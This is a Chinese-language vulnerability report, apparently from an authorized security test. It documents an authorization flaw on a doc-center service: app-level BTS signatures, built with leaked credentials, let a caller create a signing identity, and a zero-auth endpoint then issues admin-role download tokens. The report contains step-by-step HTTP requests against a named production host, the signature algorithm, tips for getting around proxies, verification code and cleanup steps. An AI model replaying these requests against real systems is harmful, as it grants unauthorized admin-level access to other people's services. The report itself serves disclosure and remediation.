# SDP doc-center /v0.1/m/cs/token_key 未授权写 CS 签名身份

## 结论
`POST /v0.1/m/cs/token_key` 只要求前置网关层面的**应用级 BTS 签名**，没有用户级授权判定、也不校验 service_name 归属。
持该应用 BTS 者可创建任意名 CS 签名身份；配套 `POST /v0.1/visitor/cs/token` **零认证**，会用新写入的
secret_key 现场签出 policy 固定为 `uid=1000 / role=admin` 的令牌。

外推结论（已证否边界）：影响面是「可创建任意名 signing 身份并通过零认证 visitor 端点取得 admin 策略令牌」，
既有真实服务的配置写前/写后逐字节不变，未被篡改。

## 前置条件
1. 目标 doc-center 的应用级 BTS 凭据：`token` + `mac_key`（本任务来自 finding#658：配置模板回吐未脱敏的
   app token/mac_key；doc-center 每请求回调 `<bts-host>/v1/tokens/{id}/valid` 取 mac_key 验签）。
2. 能直连 `doc-center.sdp.cn.ndhy.com:443`（Kong 3.11 EE 前置）。
   - 独立 VPS 出口实测直连；
   - 平台/企业 CONNECT 代理常 502 / 0 字节，属**假阴性**：python `requests.Session().trust_env=False`，
     curl 用 `--noproxy '*'`（必要时 `--resolve host:443:ip` 钉 SNI）。
3. 不需要任何 UC 账号、Cookie、person 身份头（加了也不改变行为）。

## BTS 签名（写请求唯一的门槛）
```
sign_str = nonce + "\n" + METHOD + "\n" + path_with_query + "\n" + bare_host
mac      = base64( HMAC-SHA256(mac_key, sign_str) )
Authorization: BTS id="<token>",nonce="<epoch_ms>:<8位随机>",mac="<mac>"
```
`path` 含 query，`host` 不带协议与端口。时间戳漂移过大或 path 漏 query 会直接验签失败。

## 复现步骤
自建唯一名字（示例 `zzqprobe3255144a556`），避免与真实服务重名。

### 1) 签名原语自检 + 取路由
```
GET /v2/api-docs HTTP/2
Host: doc-center.sdp.cn.ndhy.com
Authorization: BTS id="<DOC_CENTER_BTS_TOKEN>",nonce="<ms>:<rand8>",mac="<mac>"
```
预期 `200`，约 145 KB Swagger 2.0 JSON（实测 174 个 path）。拿到 200 就说明 BTS 伪造被采信。

### 2) 基线：零认证 visitor 端点作为读回 oracle
```
POST /v0.1/visitor/cs/token HTTP/2
Host: doc-center.sdp.cn.ndhy.com
Content-Type: application/json
（不带任何 Authorization）

{"service_name":"zzqprobe3255144a556","token_type":"DOWNLOAD_NORMAL_PATH","path":"/zzqprobe3255144a556.txt"}
```
预期 `417`，body 约 276 B：
`{"code":"WAF/INTERNAL_SERVER_ERROR","message":"缺少参数:服务\"zzqprobe3255144a556\"未设置accessKey,secretKey"}`
→ 该名字尚无密钥，即\"写入前\"状态。

### 3) 无用户级授权判定即受理写入
```
POST /v0.1/m/cs/token_key HTTP/2
Host: doc-center.sdp.cn.ndhy.com
Authorization: BTS id="<DOC_CENTER_BTS_TOKEN>",nonce="<ms>:<rand8>",mac="<mac>"
Content-Type: application/json

{"service_name":"zzqprobe3255144a556","access_key":"<AK_TEST>","secret_key":"<SK_TEST>"}
```
预期 `200`，**响应体 0 字节**。（`<AK_TEST>/<SK_TEST>` 为自建测试值，非真实凭据。）

### 4) 复读 oracle：写入真实生效
同第 2 步请求，预期翻为 `200`，约 441 B：
```json
{
  "date_time": null,
  "token": "zzqprobe3255144a556:<AK_TEST>:<SIG>",
  "policy": "eyJwYXRoIjoiL3p6cXByb2JlMzI1NTE0NGE1NTYudHh0IiwidWlkIjoxMDAwLCJyb2xlIjoiYWRtaW4iLCJwb2xpY3lUeXBlIjoiZG93bmxvYWQifQ",
  "expire_at": "<epoch_ms>",
  "string_to_sign": "<expire>\n/v0.1/download?path=/zzqprobe3255144a556.txt\nGET\n{\"path\":\"/zzqprobe3255144a556.txt\",\"uid\":1000,\"role\":\"admin\",\"policyType\":\"download\"}"
}
```
policy 解码 = `{"path":"/zzqprobe3255144a556.txt","uid":1000,"role":"admin","policyType":"download"}`
→ 无需任何身份，直接拿到 admin 策略的下载令牌。

### 5) 证明 secret_key 也真的被存储并参与签名（离线）
```python
import base64, hmac, hashlib
sig = base64.urlsafe_b64encode(
    hmac.new(SK_TEST.encode(), string_to_sign.encode(), hashlib.sha1).digest()
).decode().rstrip("=")
assert sig == token.split(":")[2]   # MATCH
```
实测：sha1 命中，sha256 / md5 均不匹配（唯一命中 sha1）→ 说明隐式约定是 HMAC-SHA1 + base64url(无 padding)。

### 6) 越界对照（证明没有破坏既有配置）
对既有真实服务名（示例 `prod_content_uc_gateway`）在写前、写后各跑一次零认证 visitor 请求：
两次均 `417`、约 280 B、body 逐字节一致 → 既有服务配置未被改动。

### 7) 清理（端点无 DELETE，只能空值覆盖）
```
POST /v0.1/m/cs/token_key
{"service_name":"zzqprobe3255144a556","access_key":"","secret_key":""}
```
→ `200` / 0 B；oracle 复读回到 `417`「未设置accessKey」⇒ 不再签发。
注意：会残留一条空值自建行，无法删除。

## 判据
- 成立：写端点 200/0B **且** 零认证 visitor 请求从 417 翻为 200 **且** token 第三段 == base64url(HMAC-SHA1(secret_key, string_to_sign))。
- 不成立：写后 oracle 仍 417 / 不产生 token，或签名段对不上（则只能算\"配置被接受的假象\"，不要报漏洞）。

## 影响与定级
- high：可凭空创建任意名 signing 身份，并即时取得 `uid=1000 / role=admin` 的 CS 策略令牌；
  结合内容服务 `/v0.1/download`、`/v0.1/upload`、`/v0.1/dentries` 面可进一步做对象读写（另见同链路条目）。
- 未达成：未篡改既有服务配置；端点不具备管理面全量配置写能力；无 DELETE 因此清理不彻底。

## 时间线与痕迹
出口 VPS 134.122.169.32（AGENT 任务），2026-11-12 03:12–03:14 UTC，8 个请求、间隔 4.6 s，
`requests(trust_env=False, verify=False)`，只操作自建唯一 service_name。
